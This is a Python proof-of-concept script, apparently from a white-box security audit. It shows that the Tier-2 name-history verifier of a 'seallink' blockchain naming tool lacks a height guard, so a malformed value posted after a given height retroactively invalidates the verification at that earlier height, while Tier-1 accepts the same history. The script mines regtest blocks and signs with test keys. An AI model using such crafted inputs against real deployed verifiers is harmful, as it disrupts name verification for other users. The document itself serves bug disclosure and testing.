#!/usr/bin/env python3
"""
PoC for P2-S2-02 (NEW WHITE-BOX FINDING — Class I, HIGH):
Tier-2 SPV Missing `post_at_h` Guard on Name-Value Parsing (`tools/seallink_verifier.py:15041-15050`)
Allows ANY Post-`at_height` Owner-Authored Non-JSON / Non-UTF-8 / >520B / Non-Canonical Update to
Retroactively Brick Historical `at_height` Verification & Break Tier-1/Tier-2 Parity!

Root cause:
  - In `D25-FIX-12`, `verify_tier2_name_history_page` added `post_at_h = at_height is not None and uh > at_height`
    at `L15066` so post-`at_height` malformed SLNK frames and `0x15..0x1f` forward-only frames do NOT
    retroactively poison `at_height`.
  - However, 20 lines earlier (`L15041-15050`), owner-authored name-value validation (`minimal_pushes`,
    UTF-8, `<=520B` Restricted JCS, case-fold aliases) has NO `post_at_h` guard and unconditionally
    refuses `TICKET_PROOF_INVALID` even when `uh > at_height`!
  - Contrast: Tier-1 `resolve_name` (`L3609`: `if at_height is not None and int(uh_o) > at_height: continue`)
    skips post-`at_height` name values and ADMITS cleanly!
"""
from __future__ import annotations

from pathlib import Path
import struct
import sys

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

REGTEST_NBITS = 0x207FFFFF


def _der_u(val: int) -> bytes:
    b = val.to_bytes((val.bit_length() + 7) // 8 or 1, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def _sign_ecdsa_der(z32: bytes, sk_b: bytes, sht: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"poc-ecdsa:" + sk_b + z32), "big") % (sl._N - 1) + 1
    r_pt = sl._point_mul(sl._G, k_i)
    assert r_pt is not None
    rv = r_pt[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
    if sv_i > sl._N // 2:
        sv_i = sl._N - sv_i
    body = _der_u(rv) + _der_u(sv_i)
    return b"\x30" + bytes([len(body)]) + body + bytes([sht])


def _build_raw_tx(ver: int, vins: list[tuple[bytes, int, bytes, int, list[bytes]]], vouts: list[tuple[int, bytes]]) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, ss_b, seq_i, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + sl._encode_varint(len(ss_b)) + ss_b + struct.pack("<I", seq_i))
    out.extend(sl._encode_varint(len(vouts)))
    for val_s, spk_b in vouts:
        out.extend(struct.pack("<Q", val_s) + sl._encode_varint(len(spk_b)) + spk_b)
    if has_w:
        for *_, w_i in vins:
            out.extend(sl._encode_varint(len(w_i)))
            for it_w in w_i:
                out.extend(sl._encode_varint(len(it_w)) + it_w)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def _mine_header(ver: int, prev_hash_le: bytes, merkle_root_le: bytes, ntime: int) -> tuple[bytes, bytes]:
    target = sl.bits_to_target(REGTEST_NBITS)
    prefix = struct.pack("<I", ver) + prev_hash_le + merkle_root_le + struct.pack("<II", ntime, REGTEST_NBITS)
    for nonce in range(1000000):
        hdr = prefix + struct.pack("<I", nonce)
        h_le = sl.dsha256(hdr)
        if int.from_bytes(h_le, "little") <= target:
            return hdr, h_le
    raise RuntimeError("failed to mine regtest header")


def _build_tx_and_block(prev_raw: bytes, new_spk: bytes, sk: bytes, pk_hex: str, prev_hash_le: bytes, ntime: int, height: int, extra_vouts: list[tuple[int, bytes]] | None = None) -> tuple[bytes, dict, bytes, bytes]:
    prev_t = sl.parse_raw_tx(prev_raw)
    vouts = [(1000, new_spk)] + (extra_vouts or [])
    utx = sl.parse_raw_tx(_build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, [])], vouts))
    sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk_hex)) + b"\x88\xac"
    sh = sl.compute_bip143_sighash(utx, 0, sc, 1000, 0x01)
    wit = [_sign_ecdsa_der(sh, sk, 0x01), bytes.fromhex(pk_hex)]
    tx_raw = _build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, wit)], vouts)
    tx_t = sl.parse_raw_tx(tx_raw)
    w_res = b"\x00" * 32
    w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + tx_t["wtxid_le"]) + w_res)
    cb_raw = _build_raw_tx(1, [(b"\x00" * 32, 0xFFFFFFFF, b"\x01\x01", 0xFFFFFFFF, [w_res])], [(5000, b"\x6a\x24\xaa\x21\xa9\xed" + w_comm)])
    cb_t = sl.parse_raw_tx(cb_raw)
    hdr, h_le = _mine_header(0x00010004, prev_hash_le, sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"]), ntime)
    proof = {
        "block_hash": h_le[::-1].hex(),
        "block_header_hex": hdr.hex(),
        "block_height": height,
        "coinbase_merkle_branch": [tx_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "tx_hex": tx_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
        "wtxid_branch": ["00" * 32],
        "wtxid_coinbase_branch": [tx_t["wtxid"]],
    }
    return tx_raw, proof, hdr, h_le


def main() -> None:
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/Hex64", "zz", require_jsonschema=True) == "WIRE_MEMBER"

    t0 = 1700000000
    gen_hdr, gen_le = _mine_header(1, b"\x00" * 32, sl.dsha256(b"gen-p2-s2-02"), t0)
    gen_hex = gen_le[::-1].hex()

    sk1 = sl.sha256(b"p2-s2-02-sk1")
    pk1 = sl.compressed_pubkey(sk1)
    pol1 = {"kind": "key", "pk": pk1}
    spk1, _ = sl.compile_script_policy(pol1)
    name = "id/post-at-val"
    rand = sl.sha256(b"p2-s2-02-rand")[:20]

    prev_new_raw = _build_raw_tx(
        0x7100, [(b"\x21" * 32, 0, b"", 0xFFFFFFFF, [])],
        [(1000, sl.encode_name_output("NAME_NEW", spk1, hash20=sl.hash160(rand + name.encode())))],
    )
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=name.encode(), rand=rand, value=b"{}")
    fu_raw, pf_fu, h1_hdr, h1_le = _build_tx_and_block(prev_new_raw, fu_spk, sk1, pk1, gen_le, t0 + 600, height=1)
    fu_txid = sl.parse_raw_tx(fu_raw)["txid"]

    h2_hdr, h2_le = _mine_header(0x00010004, h1_le, sl.dsha256(b"b2-p2-02"), t0 + 1200)
    h3_hdr, h3_le = _mine_header(0x00010004, h2_le, sl.dsha256(b"b3-p2-02"), t0 + 1800)

    v = sv.Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=gen_hex,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "artifact-notarization"},
    )

    # Post-at_height (h=4 > at_height=2) SIGHASH_ALL self-update writing non-JSON / non-UTF-8 / >520B / {"Link":1}
    for label, bad_val in [
        ("non-JSON string", b"retired-name"),
        ("non-UTF-8 bytes", b"\xff\xfe"),
        ("non-canonical JCS", b'{"a": 1}'),
        ("case-fold alias", b'{"Link":1}'),
    ]:
        u1_spk = sl.encode_name_output("NAME_UPDATE", spk1, name=name.encode(), value=bad_val)
        u1_raw, pf_u1, h4_hdr, h4_le = _build_tx_and_block(fu_raw, u1_spk, sk1, pk1, h3_le, t0 + 2400, height=4)
        u1_txid = sl.parse_raw_tx(u1_raw)["txid"]

        page_bad = {
            "type": "seallink-tier2-name-history/1",
            "network": "regtest",
            "genesis": gen_hex,
            "name": name,
            "registration": {"txid": fu_txid, "vout": 0},
            "limit": 10,
            "has_more": False,
            "headers": [
                {"height": 0, "header_hex": gen_hdr.hex()},
                {"height": 1, "header_hex": h1_hdr.hex()},
                {"height": 2, "header_hex": h2_hdr.hex()},
                {"height": 3, "header_hex": h3_hdr.hex()},
                {"height": 4, "header_hex": h4_hdr.hex()},
            ],
            "updates": [pf_fu, pf_u1],
        }
        assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page_bad, require_jsonschema=True) is None

        # Positive Exploit (Tier-2): Retroactively bricks at_height=2 with TICKET_PROOF_INVALID (L15041-15050)!
        res_t2 = v.verify_tier2_name_history_page(page_bad, pol1, current_time=t0 + 2460, at_height=2)
        assert res_t2.verdict == "REFUSE" and res_t2.refusal_code == "TICKET_PROOF_INVALID", (
            f"Expected Tier-2 retroactive brick on {label}, got {res_t2}"
        )

        # Negative Control A (Tier-1 Parity): Exact same history ADMITS on Tier-1 resolve_name(at_height=2)!
        bh1, bh4 = h1_le[::-1].hex(), h4_le[::-1].hex()
        cv_t1 = sv.ChainView({
            "network": "regtest", "genesis": gen_hex, "tip_height": 4, "tip_hash": bh4, "now": t0 + 2460,
            "blocks": {bh1: 1, bh4: 4}, "txs": {},
            "names": {
                name: {
                    "registration": {"txid": fu_txid, "vout": 0},
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE", "txid": fu_txid, "vout": 0, "confirmed_height": 1, "block_hash": bh1,
                            "owner_policy": pol1, "firstupdate_self_funded": True, "output_script_hex": fu_spk.hex(),
                        },
                        {
                            "op": "NAME_UPDATE", "txid": u1_txid, "vout": 0, "confirmed_height": 4, "block_hash": bh4,
                            "owner_policy": pol1, "output_script_hex": u1_spk.hex(),
                            "prev_input": {"txid": fu_txid, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x01]},
                        },
                    ],
                }
            },
        })
        nrec_t1, err_t1 = v.resolve_name(name, cv_t1, expected_owner_policy=pol1, at_height=2)
        assert err_t1 is None and nrec_t1 is not None, f"Tier-1 parity control failed on {label}: {err_t1}"

    # Negative Control B (Tier-2 post_at_h SLNK works): clean value b"{}" + post-at_height 0x15 ADMITS!
    u1_ok_spk = sl.encode_name_output("NAME_UPDATE", spk1, name=name.encode(), value=b"{}")
    opret_15 = bytes([0x6A, 0x05]) + b"SLNK" + bytes([0x15, 0x01, 0xAA])
    _, pf_ok15, h4_ok_hdr, _ = _build_tx_and_block(fu_raw, u1_ok_spk, sk1, pk1, h3_le, t0 + 2400, height=4, extra_vouts=[(0, opret_15)])
    page_ok15 = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": gen_hex,
        "name": name,
        "registration": {"txid": fu_txid, "vout": 0},
        "limit": 10,
        "has_more": False,
        "headers": [
            {"height": 0, "header_hex": gen_hdr.hex()},
            {"height": 1, "header_hex": h1_hdr.hex()},
            {"height": 2, "header_hex": h2_hdr.hex()},
            {"height": 3, "header_hex": h3_hdr.hex()},
            {"height": 4, "header_hex": h4_ok_hdr.hex()},
        ],
        "updates": [pf_fu, pf_ok15],
    }
    res_ok15 = v.verify_tier2_name_history_page(page_ok15, pol1, current_time=t0 + 2460, at_height=2)
    assert res_ok15.verdict == "ADMIT", f"Tier-2 post_at_h 0x15 control failed: {res_ok15}"

    print("PASS P2-S2-02 (NEW Class I, HIGH): Confirmed Tier-2 SPV misses post_at_h guard on value parsing (L15041-15050), retroactively bricking at_height=2 on post-at_height non-JSON/non-UTF-8/non-canonical/alias values while Tier-1 ADMITS.")


if __name__ == "__main__":
    main()
